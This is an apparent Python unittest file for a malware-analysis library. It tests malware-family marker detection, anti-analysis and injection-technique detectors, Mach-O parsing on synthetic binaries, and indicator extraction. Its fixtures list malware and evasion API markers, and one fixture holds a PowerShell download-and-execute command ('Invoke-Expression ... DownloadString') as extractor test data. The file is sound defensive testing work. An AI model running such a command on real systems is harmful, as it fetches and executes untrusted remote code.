"""Testes do lote E02 (grupo E): malware e engenharia reversa.

Fixtures sintéticas em memória; nenhuma requisição sai para a rede
(todos os módulos do lote são offline) e nenhum acesso a disco.
"""

import base64
import hashlib
import plistlib
import struct
import unittest

from garbage_intel.errors import ValidationError
from garbage_intel.modules import (
    anti_analysis as anti,
    family_detect as fam,
    indicator_tools_cand_e1 as ind,
    macho_deep as macho,
)

BENIGN = "hello world this is a benign document about cats and gardens"


# ---------------------------------------------------------------------------
# family_detect: fixtures por família (texto + imports)
# ---------------------------------------------------------------------------

FAMILY_FIXTURES = {
    "detect_emotet_markers": ("emotet loader epoch3 rundll32.exe payload.cpl", ["WinHttpOpen", "CryptEncrypt"]),
    "detect_trickbot_markers": ("trickbot pwgrab64 injectDll64 dynconfig mcconf", ["WinHttpSendRequest", "CryptProtectMemory"]),
    "detect_qakbot_markers": ("qakbot qbot obama123 pin.exe", ["WSAStartup", "CryptUnprotectData"]),
    "detect_dridex_markers": ("dridex config.bin botnet", ["WinHttpOpen", "CryptImportKey"]),
    "detect_zeus_markers": ("zeus zbot webinjects config.txt", ["HttpSendRequestA", "WSAConnect"]),
    "detect_agenttesla_markers": ("agenttesla smtp.mail.example.com ftp://x/y keylog", ["SmtpClient", "FtpWebRequest"]),
    "detect_remcos_markers": ("remcos remcos.exe keylogger", ["GetAsyncKeyState", "SetWindowsHookEx"]),
    "detect_asyncrat_markers": ("asyncrat AsyncClient asyncrat.exe", ["TcpClient", "SslStream"]),
    "detect_njrat_markers": ("njrat njq8 njrat.exe", ["TcpClient", "GetForegroundWindow"]),
    "detect_formbook_markers": ("formbook xloader formgrabber", ["HttpSendRequestW", "CryptEncrypt"]),
    "detect_lokibot_markers": ("lokibot loki-bot stealer", ["CryptUnprotectData", "FindFirstFileA"]),
    "detect_redline_markers": ("redline RedLineStealer Login Data", ["CryptUnprotectData", "GetEnvironmentVariableW"]),
    "detect_vidar_markers": ("vidar vidar stealer cookies Login Data", ["WinHttpSendRequest", "CryptUnprotectData"]),
    "detect_raccoon_markers": ("raccoon raccoon stealer", ["CryptUnprotectData", "WinHttpSendRequest"]),
    "detect_mirai_markers": ("mirai /bin/busybox telnet /dev/watchdog dvrHelper", ["socket", "connect"]),
    "detect_gafgyt_markers": ("gafgyt bashlite /bin/sh /proc/net/route", ["socket", "connect"]),
    "detect_xorddos_markers": ("xorddos XorDDoS /proc/self/exe", ["socket", "connect"]),
    "detect_ramnit_markers": ("ramnit rmnnt svchost.exe", ["CreateRemoteThread", "WriteProcessMemory"]),
    "detect_sality_markers": ("sality salit .vba", ["CreateRemoteThread", "WriteProcessMemory"]),
    "detect_cobalt_strike_beacon": ("cobalt strike beacon.dll malleable-c2 watermark", ["WinHttpOpenRequest", "VirtualAlloc"]),
}

ANTI_FIXTURES = {
    "detect_anti_vm_checks": ("vmware virtualbox VBoxService vmtoolsd", ["RegOpenKeyExA", "GetAdaptersInfo"]),
    "detect_anti_debug_apis": ("IsDebuggerPresent CheckRemoteDebuggerPresent", ["IsDebuggerPresent", "CheckRemoteDebuggerPresent"]),
    "detect_timing_checks": ("GetTickCount QueryPerformanceCounter rdtsc", ["GetTickCount", "QueryPerformanceCounter"]),
    "detect_sandbox_evasion_strings": ("sandbox cuckoo any.run virustotal", ["FindWindowA"]),
    "detect_peb_debugger_flags": ("BeingDebugged NtGlobalFlag ProcessHeap", ["NtQueryInformationProcess"]),
    "detect_hardware_breakpoint_checks": ("Dr0 Dr7 GetThreadContext CONTEXT_DEBUG_REGISTERS", ["GetThreadContext"]),
    "detect_cpuid_fingerprinting": ("CPUID __cpuid GenuineIntel Hypervisor", ["__cpuid"]),
    "detect_user_interaction_checks": ("GetCursorPos GetAsyncKeyState GetLastInputInfo", ["GetCursorPos", "GetLastInputInfo"]),
    "detect_sleep_evasion": ("Sleep(600000) NtDelayExecution WaitForSingleObject", ["Sleep", "NtDelayExecution"]),
    "detect_apc_injection_markers": ("QueueUserAPC NtQueueApcThread", ["QueueUserAPC", "OpenThread"]),
    "detect_thread_hijacking_markers": ("SuspendThread SetThreadContext ResumeThread", ["SuspendThread", "ResumeThread"]),
    "detect_host_fingerprint_checks": ("GetComputerName GetUserName SANDBOX", ["GetComputerNameA", "GetUserNameA"]),
    "detect_resource_checks": ("GlobalMemoryStatusEx GetDiskFreeSpaceEx NUMBER_OF_PROCESSORS", ["GlobalMemoryStatusEx", "GetSystemInfo"]),
    "detect_parent_process_check": ("NtQueryInformationProcess ProcessBasicInformation InheritedFromUniqueProcessId explorer.exe", ["NtQueryInformationProcess"]),
    "detect_api_unhooking_markers": ("ntdll.dll NtProtectVirtualMemory Unhook WriteProcessMemory", ["NtProtectVirtualMemory", "WriteProcessMemory"]),
    "detect_etw_patching_markers": ("EtwEventWrite EtwEventRegister ntdll.dll NtTraceEvent", ["EtwEventWrite"]),
    "detect_amsi_patching_markers": ("AmsiScanBuffer amsi.dll AmsiInitialize", ["AmsiScanBuffer", "VirtualProtect"]),
    "detect_process_hollowing_markers": ("NtUnmapViewOfSection CreateProcessA ResumeThread SetThreadContext", ["NtUnmapViewOfSection", "CreateProcessA"]),
    "detect_dll_injection_markers": ("WriteProcessMemory CreateRemoteThread LoadLibraryA VirtualAllocEx", ["WriteProcessMemory", "CreateRemoteThread"]),
}


def _make_positive(module, fixtures, key):
    def test(self):
        fn = getattr(module, key)
        text, imports = fixtures[key]
        result = fn(text, imports)
        self.assertTrue(result["detected"], result)
        self.assertGreaterEqual(result["score"], 30)
        self.assertGreater(result["total_markers"], 0)
        self.assertIn(result["confidence"], ("baixa", "média", "alta"))
        # bytes também funcionam
        result_bytes = fn(text.encode(), imports)
        self.assertTrue(result_bytes["detected"])
    return test


def _make_negative(module, key):
    def test(self):
        fn = getattr(module, key)
        result = fn(BENIGN)
        self.assertFalse(result["detected"])
        self.assertEqual(result["score"], 0)
        self.assertEqual(result["total_markers"], 0)
    return test


class TestFamilyDetect(unittest.TestCase):
    def test_entrada_vazia_e_tipo_invalido(self):
        for bad in (None, b"", "", 123, ["emotet"]):
            with self.assertRaises(ValidationError, msg=repr(bad)):
                fam.detect_emotet_markers(bad)

    def test_imports_invalido(self):
        with self.assertRaises(ValidationError):
            fam.detect_emotet_markers("emotet", imports="WinHttpOpen")
        with self.assertRaises(ValidationError):
            fam.detect_emotet_markers("emotet", imports=[123])

    def test_marcador_isolado_nao_detecta(self):
        result = fam.detect_emotet_markers("epoch")
        self.assertFalse(result["detected"])
        self.assertEqual(result["family"], "Emotet")

    def test_score_limitado_a_100(self):
        text = " ".join([
            "emotet", "epoch1", "control panel", "rundll32.exe",
            "x.cpl", "winhttp", "WinHttpOpen", "WinHttpConnect",
            "WinHttpOpenRequest", "CryptEncrypt", "CryptDecrypt",
        ])
        result = fam.detect_emotet_markers(text)
        self.assertLessEqual(result["score"], 100)
        self.assertTrue(result["detected"])


class TestAntiAnalysis(unittest.TestCase):
    def test_entrada_vazia_e_tipo_invalido(self):
        for bad in (None, b"", "", 42):
            with self.assertRaises(ValidationError, msg=repr(bad)):
                anti.detect_anti_debug_apis(bad)

    def test_mitre_presente(self):
        result = anti.detect_dll_injection_markers(
            "WriteProcessMemory CreateRemoteThread LoadLibraryA VirtualAllocEx")
        self.assertEqual(result["mitre"], "T1055.001")
        self.assertEqual(result["technique"], "Injeção de DLL")

    def test_marcador_isolado_nao_detecta(self):
        result = anti.detect_anti_debug_apis("IsDebuggerPresent")
        self.assertFalse(result["detected"])


for _name, _fix in FAMILY_FIXTURES.items():
    setattr(TestFamilyDetect, f"test_{_name}_positivo",
            _make_positive(fam, FAMILY_FIXTURES, _name))
    setattr(TestFamilyDetect, f"test_{_name}_benigno",
            _make_negative(fam, _name))

for _name, _fix in ANTI_FIXTURES.items():
    setattr(TestAntiAnalysis, f"test_{_name}_positivo",
            _make_positive(anti, ANTI_FIXTURES, _name))
    setattr(TestAntiAnalysis, f"test_{_name}_benigno",
            _make_negative(anti, _name))


# ---------------------------------------------------------------------------
# macho_deep: construtores de fixtures Mach-O
# ---------------------------------------------------------------------------

def _uleb(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)


def _lc(cmd, payload=b""):
    return struct.pack("<II", cmd, 8 + len(payload)) + payload


def _build_macho(cmds, blobs=()):
    header = struct.pack("<8I", 0xFEEDFACF, 0x100000C, 3, 2, len(cmds),
                         sum(len(c) for c in cmds), 0, 0)
    return header + b"".join(cmds) + b"".join(blobs)


def _seg64(name, vmaddr, vmsize, fileoff, filesize, maxprot, initprot):
    segname = name.encode().ljust(16, b"\x00")
    return _lc(0x19, segname + struct.pack("<QQQQIIII", vmaddr, vmsize,
                                           fileoff, filesize, maxprot,
                                           initprot, 0, 0))


def _dyld_info(fields):
    return _lc(0x80000022, struct.pack("<10I", *fields))


def _build_trie(entries):
    child_blobs = []
    for _sym, flags, addr in entries:
        term = _uleb(flags) + _uleb(addr)
        child_blobs.append(_uleb(len(term)) + term + b"\x00")
    offsets = [0] * len(entries)
    for _ in range(5):
        root = bytearray()
        root += _uleb(0)
        root.append(len(entries))
        for (sym, _f, _a), off in zip(entries, offsets):
            root += sym.encode() + b"\x00" + _uleb(off)
        base = len(root)
        new_offsets = []
        pos = base
        for cb in child_blobs:
            new_offsets.append(pos)
            pos += len(cb)
        if new_offsets == offsets:
            break
        offsets = new_offsets
    return bytes(root) + b"".join(child_blobs)


def _build_signed_macho(adhoc=False, tamper=False):
    """Mach-O 64 com LC_CODE_SIGNATURE válido (SHA-256, 1 página)."""
    ident = "-" if adhoc else "com.example.test"
    team = "" if adhoc else "TEAM123456"
    flags = 0x2 if adhoc else 0
    # Tamanho do CodeDirectory (header 64 + ident + team + 1 hash SHA-256).
    cd_len = 64 + len(ident) + 1 + len(team) + 1 + 32
    sig_len = 20 + cd_len  # superblob: 12 + 8 (índice) + CodeDirectory
    seg = _seg64("__TEXT", 0x100000000, 0x1000, 0, 120, 5, 5)
    sig_cmd = _lc(0x1D, struct.pack("<II", 120, sig_len))
    cmds = [seg, sig_cmd]
    code = _build_macho(cmds)
    assert len(code) == 120, len(code)
    code_limit = len(code)
    page_hash = hashlib.sha256(code).digest()
    ident_off = 64
    team_off = ident_off + len(ident) + 1
    hash_off = team_off + len(team) + 1
    cd = struct.pack(
        ">9I4B4IQ",
        0xFADE0C02, cd_len, 0x20100, flags, hash_off, ident_off,
        0, 1, code_limit, 32, 2, 0, 12, 0, 0, team_off, 0, 0,
    )
    assert len(cd) == 64, len(cd)
    cd += ident.encode() + b"\x00" + team.encode() + b"\x00" + page_hash
    assert len(cd) == cd_len, (len(cd), cd_len)
    superblob = struct.pack(">III", 0xFADE0CC0, sig_len, 1)
    superblob += struct.pack(">II", 0, 20)
    superblob += cd
    assert len(superblob) == sig_len
    data = code + superblob
    if tamper:
        data = bytearray(data)
        data[50] ^= 0xFF
        data = bytes(data)
    return data


class TestMachoDeep(unittest.TestCase):
    def test_load_commands(self):
        data = _build_macho([
            _lc(0x1B, b"\x01" * 16),
            _seg64("__TEXT", 0x100000000, 0x1000, 0, 0x1000, 5, 5),
        ])
        cmds = macho.parse_macho_load_commands(data)
        self.assertEqual(len(cmds), 2)
        self.assertEqual(cmds[0]["cmd_name"], "LC_UUID")
        self.assertEqual(cmds[1]["cmd_name"], "LC_SEGMENT_64")
        self.assertEqual(cmds[1]["cmdsize"], 72)
        self.assertEqual(cmds[1]["offset"], 32 + 24)

    def test_load_commands_magic_invalido(self):
        with self.assertRaises(ValidationError):
            macho.parse_macho_load_commands(b"NOTMACHO" + b"\x00" * 40)
        with self.assertRaises(ValidationError):
            macho.parse_macho_load_commands(b"")
        with self.assertRaises(ValidationError):
            macho.parse_macho_load_commands(None)

    def test_load_commands_truncado(self):
        header = struct.pack("<8I", 0xFEEDFACF, 0x100000C, 3, 2, 5, 100, 0, 0)
        with self.assertRaises(ValidationError):
            macho.parse_macho_load_commands(header)

    def test_dyld_info(self):
        blob = b"\x40mySymbol\x00\x90\x00"
        tmp = _dyld_info([0] * 10)
        base = 32 + len(tmp)
        data = _build_macho([_dyld_info([0, 0, base, len(blob), 0, 0, 0, 0, 0, 0])], [blob])
        info = macho.parse_macho_dyld_info(data)
        self.assertTrue(info["present"])
        self.assertEqual(info["cmd_name"], "LC_DYLD_INFO_ONLY")
        self.assertEqual(info["streams"]["bind_off"], base)
        self.assertEqual(info["streams"]["bind_size"], len(blob))

    def test_dyld_info_ausente(self):
        data = _build_macho([_lc(0x1B, b"\x01" * 16)])
        self.assertFalse(macho.parse_macho_dyld_info(data)["present"])
        self.assertEqual(macho.parse_macho_function_starts(data), [])
        self.assertEqual(macho.parse_macho_data_in_code(data), [])
        self.assertEqual(macho.parse_macho_symbol_table(data), [])

    def test_bind_opcodes(self):
        blob = b"\x40mySymbol\x00\x90\x00"
        tmp = _dyld_info([0] * 10)
        base = 32 + len(tmp)
        data = _build_macho([_dyld_info([0, 0, base, len(blob), 0, 0, 0, 0, 0, 0])], [blob])
        ops = macho.parse_macho_bind_opcodes(data)
        self.assertEqual([op["name"] for op in ops],
                         ["BIND_OPCODE_SET_SYMBOL_TRAILING_FLAGS_IMM",
                          "BIND_OPCODE_DO_BIND", "BIND_OPCODE_DONE"])
        self.assertEqual(ops[0]["symbol"], "mySymbol")

    def test_bind_opcodes_stream_invalido_e_vazio(self):
        blob = b"\x40mySymbol\x00\x90\x00"
        tmp = _dyld_info([0] * 10)
        base = 32 + len(tmp)
        data = _build_macho([_dyld_info([0, 0, base, len(blob), 0, 0, 0, 0, 0, 0])], [blob])
        self.assertEqual(macho.parse_macho_bind_opcodes(data, "weak_bind"), [])
        with self.assertRaises(ValidationError):
            macho.parse_macho_bind_opcodes(data, "inexistente")
        with self.assertRaises(ValidationError):
            macho.parse_macho_bind_opcodes(_build_macho([_lc(0x1B, b"\x01" * 16)]))

    def test_chained_fixups(self):
        seg_struct = struct.pack("<IHHQIH", 24, 4096, 1, 0, 0, 1) + struct.pack("<H", 0x1234)
        starts = struct.pack("<II", 1, 8) + seg_struct
        blob = struct.pack("<7I", 1, 28, 0, 0, 0, 1, 0) + starts
        tmp = _lc(0x34, struct.pack("<II", 0, 0))
        base = 32 + len(tmp)
        cmd = _lc(0x34, struct.pack("<II", base, len(blob)))
        data = _build_macho([cmd], [blob])
        result = macho.parse_macho_chained_fixups(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["fixups_version"], 1)
        self.assertEqual(result["imports_count"], 0)
        seg = result["segments"][0]
        self.assertTrue(seg["present"])
        self.assertEqual(seg["page_size"], 4096)
        self.assertEqual(seg["page_count"], 1)
        self.assertEqual(seg["page_start"], [0x1234])

    def test_chained_fixups_ausente(self):
        data = _build_macho([_lc(0x1B, b"\x01" * 16)])
        self.assertFalse(macho.parse_macho_chained_fixups(data)["present"])

    def test_function_starts(self):
        blob = bytes([0x10, 0x20, 0x30, 0x00])
        tmp = _lc(0x26, struct.pack("<II", 0, 0))
        base = 32 + len(tmp)
        data = _build_macho([_lc(0x26, struct.pack("<II", base, len(blob)))], [blob])
        self.assertEqual(macho.parse_macho_function_starts(data), [0x10, 0x30, 0x60])

    def test_data_in_code(self):
        blob = struct.pack("<IHH", 0x100, 16, 1) + struct.pack("<IHH", 0x200, 8, 3)
        tmp = _lc(0x29, struct.pack("<II", 0, 0))
        base = 32 + len(tmp)
        data = _build_macho([_lc(0x29, struct.pack("<II", base, len(blob)))], [blob])
        entries = macho.parse_macho_data_in_code(data)
        self.assertEqual(len(entries), 2)
        self.assertEqual(entries[0]["kind_name"], "DATA")
        self.assertEqual(entries[1]["kind_name"], "JUMP_TABLE16")
        self.assertEqual(entries[1]["offset"], 0x200)

    def test_encryption_info(self):
        data = _build_macho([_lc(0x21, struct.pack("<III", 0x1000, 0x2000, 1))])
        result = macho.parse_macho_encryption_info(data)
        self.assertTrue(result["present"])
        self.assertTrue(result["encrypted"])
        self.assertEqual(result["cryptoff"], 0x1000)
        self.assertEqual(result["cryptsize"], 0x2000)
        plain = _build_macho([_lc(0x1B, b"\x01" * 16)])
        self.assertFalse(macho.parse_macho_encryption_info(plain)["present"])

    def test_main(self):
        data = _build_macho([_lc(0x80000028, struct.pack("<QQ", 0x1234, 0x800000))])
        result = macho.parse_macho_main(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["entryoff"], 0x1234)
        self.assertEqual(result["stacksize"], 0x800000)
        self.assertFalse(macho.parse_macho_main(_build_macho([]))["present"])

    def test_build_version(self):
        tool = struct.pack("<II", 1, 0x000F0000)
        build = _lc(0x32, struct.pack("<IIII", 1, 0x000D0000, 0x000E0000, 1) + tool)
        minver = _lc(0x24, struct.pack("<II", 0x000C0000, 0x000D0000))
        results = macho.parse_macho_build_version(_build_macho([build, minver]))
        self.assertEqual(len(results), 2)
        self.assertEqual(results[0]["platform_name"], "macOS")
        self.assertEqual(results[0]["minos"], "13.0.0")
        self.assertEqual(results[0]["sdk"], "14.0.0")
        self.assertEqual(results[0]["tools"][0]["version"], "15.0.0")
        self.assertEqual(results[1]["minos"], "12.0.0")

    def test_source_version(self):
        value = (1 << 40) | (2 << 30) | (3 << 20) | (4 << 10) | 5
        data = _build_macho([_lc(0x2A, struct.pack("<Q", value))])
        result = macho.parse_macho_source_version(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["version"], "1.2.3.4.5")
        self.assertFalse(macho.parse_macho_source_version(_build_macho([]))["present"])

    def test_code_signature_superblob(self):
        data = _build_signed_macho()
        blob = macho.parse_macho_code_signature_superblob(data)
        self.assertEqual(blob["count"], 1)
        self.assertEqual(blob["entries"][0]["type"], 0)
        self.assertEqual(blob["entries"][0]["type_name"], "code directory")

    def test_code_directory(self):
        data = _build_signed_macho()
        cd = macho.parse_macho_code_directory(data)
        self.assertEqual(cd["identifier"], "com.example.test")
        self.assertEqual(cd["team_id"], "TEAM123456")
        self.assertEqual(cd["hash_name"], "SHA-256")
        self.assertEqual(cd["n_code_slots"], 1)
        self.assertEqual(cd["code_limit"], 120)
        self.assertEqual(len(cd["hashes"]), 1)
        self.assertFalse(cd["ad_hoc"])

    def test_code_directory_blob_isolado(self):
        data = _build_signed_macho()
        superblob = macho.parse_macho_code_signature_superblob(data)
        rel = superblob["entries"][0]["relative_offset"]
        sig_off = superblob["offset"]
        raw_cd = data[sig_off + rel:]
        cd = macho.parse_macho_code_directory(raw_cd)
        self.assertEqual(cd["identifier"], "com.example.test")

    def test_verify_signature_hashes(self):
        data = _build_signed_macho()
        result = macho.verify_macho_signature_hashes(data)
        self.assertTrue(result["verified"])
        self.assertEqual(result["pages_checked"], 1)
        self.assertEqual(result["mismatches"], [])
        tampered = _build_signed_macho(tamper=True)
        result2 = macho.verify_macho_signature_hashes(tampered)
        self.assertFalse(result2["verified"])
        self.assertEqual(result2["mismatches"], [0])

    def test_verify_sem_assinatura(self):
        with self.assertRaises(ValidationError):
            macho.verify_macho_signature_hashes(_build_macho([]))

    def test_dylib_versions(self):
        name = b"/usr/lib/libSystem.dylib\x00"
        name = name + b"\x00" * ((8 - len(name) % 8) % 8)
        cmd = _lc(0xC, struct.pack("<IIII", 24, 2, (1 << 16) | (2 << 8) | 3, (1 << 16)) + name)
        results = macho.parse_macho_dylib_versions(_build_macho([cmd]))
        self.assertEqual(len(results), 1)
        self.assertEqual(results[0]["name"], "/usr/lib/libSystem.dylib")
        self.assertEqual(results[0]["current_version"], "1.2.3")
        self.assertEqual(results[0]["compatibility_version"], "1.0.0")

    def test_list_architectures_fat_e_thin(self):
        fat = struct.pack(">II", 0xCAFEBABE, 2)
        fat += struct.pack(">IIIII", 0x100000C, 3, 48, 100, 12)
        fat += struct.pack(">IIIII", 0x7, 3, 148, 50, 12)
        fat += b"\x00" * (198 - len(fat))
        archs = macho.list_macho_architectures(fat)
        self.assertEqual(len(archs), 2)
        self.assertEqual(archs[0]["cpu"], "arm64")
        self.assertEqual(archs[0]["offset"], 48)
        self.assertEqual(archs[1]["cpu"], "x86")
        thin = macho.list_macho_architectures(_build_macho([]))
        self.assertEqual(len(thin), 1)
        self.assertEqual(thin[0]["cpu"], "arm64")

    def test_exports_trie(self):
        trie = _build_trie([("_foo", 0, 0x1000), ("_bar", 0, 0x2000)])
        tmp = _dyld_info([0] * 10)
        base = 32 + len(tmp)
        data = _build_macho([_dyld_info([0, 0, 0, 0, 0, 0, 0, 0, base, len(trie)])], [trie])
        exports = macho.parse_macho_exports_trie(data)
        by_name = {e["symbol"]: e for e in exports}
        self.assertEqual(set(by_name), {"_foo", "_bar"})
        self.assertEqual(by_name["_foo"]["address"], 0x1000)
        self.assertEqual(by_name["_bar"]["address"], 0x2000)

    def test_exports_trie_sem_dyld_info(self):
        with self.assertRaises(ValidationError):
            macho.parse_macho_exports_trie(_build_macho([]))

    def test_symbol_table(self):
        strtab = b"\x00_foo\x00_bar\x00"
        nlist = struct.pack("<IBBHQ", 1, 0x0F, 1, 0, 0x1000)
        nlist += struct.pack("<IBBHQ", 6, 0x01, 0, 0, 0)
        tmp = _lc(0x2, struct.pack("<IIII", 0, 0, 0, 0))
        base = 32 + len(tmp)
        symoff = base
        stroff = base + len(nlist)
        cmd = _lc(0x2, struct.pack("<IIII", symoff, 2, stroff, len(strtab)))
        data = _build_macho([cmd], [nlist, strtab])
        symbols = macho.parse_macho_symbol_table(data)
        self.assertEqual(len(symbols), 2)
        self.assertEqual(symbols[0]["name"], "_foo")
        self.assertEqual(symbols[0]["value"], 0x1000)
        self.assertEqual(symbols[1]["name"], "_bar")

    def test_ad_hoc_signature(self):
        signed = macho.detect_macho_ad_hoc_signature(_build_signed_macho())
        self.assertTrue(signed["present"])
        self.assertFalse(signed["ad_hoc"])
        self.assertEqual(signed["team_id"], "TEAM123456")
        adhoc = macho.detect_macho_ad_hoc_signature(_build_signed_macho(adhoc=True))
        self.assertTrue(adhoc["ad_hoc"])
        self.assertEqual(adhoc["identifier"], "-")
        self.assertEqual(adhoc["team_id"], "")
        unsigned = macho.detect_macho_ad_hoc_signature(_build_macho([]))
        self.assertFalse(unsigned["present"])
        self.assertFalse(unsigned["ad_hoc"])

    def test_segment_protections(self):
        data = _build_macho([
            _seg64("__TEXT", 0x100000000, 0x1000, 0, 0x1000, 5, 5),
            _seg64("__DATA", 0x100001000, 0x1000, 0x1000, 0x1000, 7, 7),
        ])
        segs = macho.parse_macho_segment_protections(data)
        self.assertEqual(len(segs), 2)
        self.assertEqual(segs[0]["initprot_str"], "RX")
        self.assertFalse(segs[0]["rwx"])
        self.assertEqual(segs[1]["initprot_str"], "RWX")
        self.assertTrue(segs[1]["rwx"])

    def test_bundle_info(self):
        plist = {
            "CFBundleIdentifier": "com.example.app",
            "CFBundleName": "Example",
            "CFBundleShortVersionString": "1.2.3",
            "CFBundleVersion": "42",
            "CFBundleExecutable": "Example",
        }
        result = macho.extract_macho_bundle_info(plistlib.dumps(plist))
        self.assertEqual(result["bundle_id"], "com.example.app")
        self.assertEqual(result["version"], "1.2.3")
        self.assertEqual(result["build"], "42")
        self.assertEqual(result["executable"], "Example")
        with self.assertRaises(ValidationError):
            macho.extract_macho_bundle_info(b"isto nao e um plist")
        with self.assertRaises(ValidationError):
            macho.extract_macho_bundle_info(b"")


# ---------------------------------------------------------------------------
# indicator_tools_cand_e1
# ---------------------------------------------------------------------------

def _b58check(version_byte, payload20):
    raw = bytes([version_byte]) + payload20
    checksum = hashlib.sha256(hashlib.sha256(raw).digest()).digest()[:4]
    alphabet = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    num = int.from_bytes(raw + checksum, "big")
    out = ""
    while num:
        num, rem = divmod(num, 58)
        out = alphabet[rem] + out
    pad = 0
    for byte in raw + checksum:
        if byte == 0:
            pad += 1
        else:
            break
    return "1" * pad + out


class TestIndicatorTools(unittest.TestCase):
    def test_extract_urls_from_binary(self):
        data = b"GET https://example.com/path?q=1 HTTP/1.1 hxxp://bad.example/x www.test.org/a end"
        urls = ind.extract_urls_from_binary(data)
        values = [u["value"] for u in urls]
        self.assertIn("https://example.com/path?q=1", values)
        self.assertIn("hxxp://bad.example/x", values)
        self.assertIn("www.test.org/a", values)
        self.assertEqual(urls[0]["offset"], data.index(b"https://"))
        self.assertIn("https://", urls[0]["context"])

    def test_extract_urls_vazio(self):
        self.assertEqual(ind.extract_urls_from_binary(b"sem urls aqui"), [])
        with self.assertRaises(ValidationError):
            ind.extract_urls_from_binary(b"")
        with self.assertRaises(ValidationError):
            ind.extract_urls_from_binary(None)

    def test_extract_mutex_names(self):
        data = b"CreateMutexA Global\\MyMutex123 Local\\TestMutex MSWinZonesCacheCounterMutex end"
        mutexes = ind.extract_mutex_names(data)
        values = [m["value"] for m in mutexes]
        self.assertIn("Global\\MyMutex123", values)
        self.assertIn("Local\\TestMutex", values)
        self.assertTrue(any("MSWinZonesCacheCounterMutex" in v for v in values))
        self.assertEqual(ind.extract_mutex_names(b"nada aqui"), [])

    def test_extract_registry_keys(self):
        data = b"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run HKEY_CURRENT_USER\\Software\\Test"
        keys = ind.extract_registry_keys_from_strings(data)
        self.assertEqual(len(keys), 2)
        self.assertEqual(keys[0]["hive"], "HKEY_LOCAL_MACHINE")
        self.assertIn("CurrentVersion", keys[0]["value"])
        self.assertEqual(keys[1]["hive"], "HKEY_CURRENT_USER")

    def test_extract_named_pipes(self):
        data = b"connect \\\\.\\pipe\\testpipe and \\\\server\\pipe\\other end"
        pipes = ind.extract_named_pipes(data)
        values = [p["value"] for p in pipes]
        self.assertIn("\\\\.\\pipe\\testpipe", values)
        self.assertIn("\\\\server\\pipe\\other", values)

    def test_extract_service_names(self):
        data = b"OpenSCManager CreateServiceA MyTestService start"
        services = ind.extract_service_names(data)
        self.assertEqual([s["value"] for s in services], ["MyTestService"])
        # Sem API do SCM por perto, o nome sozinho não vira serviço.
        self.assertEqual(ind.extract_service_names(b"MyTestService sozinho"), [])

    def test_extract_crypto_wallets(self):
        btc = _b58check(0x00, bytes(range(20)))
        doge = _b58check(0x1E, bytes(range(20, 40)))
        ltc = _b58check(0x30, bytes(range(40, 60)))
        text = (
            f"pay {btc} and 0xde0B295669a9FD93d5F28D9Ec85E40f4cb697BAe "
            f"and 4{'A'}{'1' * 93} and {doge} and {ltc}"
        )
        wallets = ind.extract_crypto_wallets(text)
        by_currency = {}
        for w in wallets:
            by_currency.setdefault(w["currency"], []).append(w["value"])
        self.assertEqual(by_currency["BTC"], [btc])
        self.assertIn("0xde0B295669a9FD93d5F28D9Ec85E40f4cb697BAe", by_currency["ETH"])
        self.assertEqual(len(by_currency["XMR"]), 1)
        self.assertEqual(by_currency["DOGE"], [doge])
        self.assertEqual(by_currency["LTC"], [ltc])

    def test_extract_crypto_wallets_checksum_invalido(self):
        # Endereço com formato BTC mas checksum errado é descartado.
        bad = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb"
        self.assertEqual(ind.extract_crypto_wallets(f"pay {bad}"), [])

    def test_extract_user_agents(self):
        data = (
            b"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            b"User-Agent: CustomAgent/1.0"
        )
        agents = ind.extract_user_agents(data)
        self.assertEqual(len(agents), 2)
        self.assertTrue(agents[0]["value"].startswith("Mozilla/5.0"))
        self.assertIn("CustomAgent/1.0", agents[1]["value"])

    def test_extract_file_paths(self):
        data = b"run C:\\Windows\\System32\\cmd.exe and \\\\server\\share\\file.txt and /etc/passwd end"
        paths = ind.extract_file_paths_from_strings(data)
        values = [p["value"] for p in paths]
        self.assertIn("C:\\Windows\\System32\\cmd.exe", values)
        self.assertIn("\\\\server\\share\\file.txt", values)
        self.assertIn("/etc/passwd", values)

    def test_extract_scheduled_task_names(self):
        data = b"task \\Microsoft\\Windows\\System32\\MyTask and schtasks /create /tn TestTask"
        tasks = ind.extract_scheduled_task_names(data)
        values = [t["value"] for t in tasks]
        self.assertTrue(any("MyTask" in v for v in values))
        self.assertTrue(any("schtasks" in v for v in values))

    def test_extract_wmi_queries(self):
        data = b"SELECT Name FROM Win32_Process WHERE Name='x' ROOT\\CIMV2 SELECT * FROM __InstanceCreationEvent"
        queries = ind.extract_wmi_queries(data)
        values = [q["value"] for q in queries]
        self.assertTrue(any("Win32_Process" in v for v in values))
        self.assertTrue(any("ROOT\\CIMV2" in v for v in values))
        self.assertTrue(any("__InstanceCreationEvent" in v for v in values))

    def test_extract_powershell_commands(self):
        encoded = base64.b64encode("Get-Process".encode("utf-16-le")).decode()
        data = (
            f"powershell.exe -EncodedCommand {encoded} "
            "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')"
        ).encode()
        cmds = ind.extract_powershell_commands(data)
        self.assertGreaterEqual(len(cmds), 2)
        encoded_cmd = next(c for c in cmds if "EncodedCommand" in c["value"])
        self.assertEqual(encoded_cmd["decoded_command"], "Get-Process")
        self.assertTrue(any("Invoke-Expression" in c["value"] for c in cmds))

    def test_extract_powershell_vazio(self):
        self.assertEqual(ind.extract_powershell_commands(b"nada de comandos aqui"), [])
        with self.assertRaises(ValidationError):
            ind.extract_powershell_commands(123)


if __name__ == "__main__":
    unittest.main()
